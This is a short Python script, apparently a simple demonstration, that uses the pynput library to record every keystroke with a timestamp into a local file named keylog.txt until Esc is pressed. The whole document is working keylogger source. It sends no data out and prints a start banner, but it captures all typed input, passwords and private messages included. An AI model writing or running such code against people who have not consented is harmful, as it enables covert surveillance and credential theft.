from pynput import keyboard
import datetime

log_file = "keylog.txt"

def on_press(key):
    try:
        with open(log_file, "a") as f:
            f.write(f"{datetime.datetime.now()} - {key.char}\n")
    except AttributeError:
        with open(log_file, "a") as f:
            f.write(f"{datetime.datetime.now()} - {key}\n")

def on_release(key):
    if key == keyboard.Key.esc:
        # Stop listener when Esc is pressed
        return False

print("=== Keylogger Started (Press ESC to stop) ===")

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
